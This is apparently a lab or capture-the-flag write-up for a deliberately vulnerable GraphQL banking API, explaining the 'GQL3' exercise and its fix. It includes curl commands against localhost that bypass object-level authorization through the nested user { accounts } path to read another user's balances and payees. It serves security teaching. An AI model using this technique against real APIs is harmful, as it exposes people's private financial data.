# GQL3: Object level authorization missing on a nested path

**Hint:** `account(id: 2)` returns nothing: someone fixed BOLA. But in GraphQL there's usually more than one
way to reach the same data.

## Exploit

The direct query is checked:

```bash
curl -s http://127.0.0.1:8000/graphql -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"query": "{ account(id: 2) { number memo } }"}'
# {"data": {"account": null}}
```

Go through the user instead. `user(username:)` returns a public profile, and `User` has an `accounts` field:

```bash
curl -s http://127.0.0.1:8000/graphql -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"query": "{ user(username: \"ben\") { accounts { number balance memo beneficiaries } } }"}'
```

Ben's accounts come back with balances and saved payees. One of the beneficiaries holds the flag.

## Why it works

In REST, each URL is a separate entry point, and the fix for API1 lives in one endpoint. In GraphQL, a
type can be reached through many paths: `account(id:)`, `me { accounts }`, `user { accounts }`,
`account { owner { accounts } }`. Each path runs a different resolver.

The developers copied the REST fix into `account(id:)`, the obvious entry point. The `User.accounts`
resolver was written for `me { accounts }`, where the user is always you, so it never checked. Then
`user(username:)` was added for public profiles and made that resolver reachable for anyone.

## Fix

`graphql_api.py`, `_accounts_of()`: the secure build refuses unless the user whose accounts are being
listed is the caller. The rule now sits on the resolver that returns accounts, so it applies on every path
that reaches it.

The general lesson: in GraphQL, put authorization on the **type or the data layer**, not on the query you
expect people to use. A query like `SELECT … FROM accounts WHERE user_id = :caller` can't leak through a
path nobody thought of.
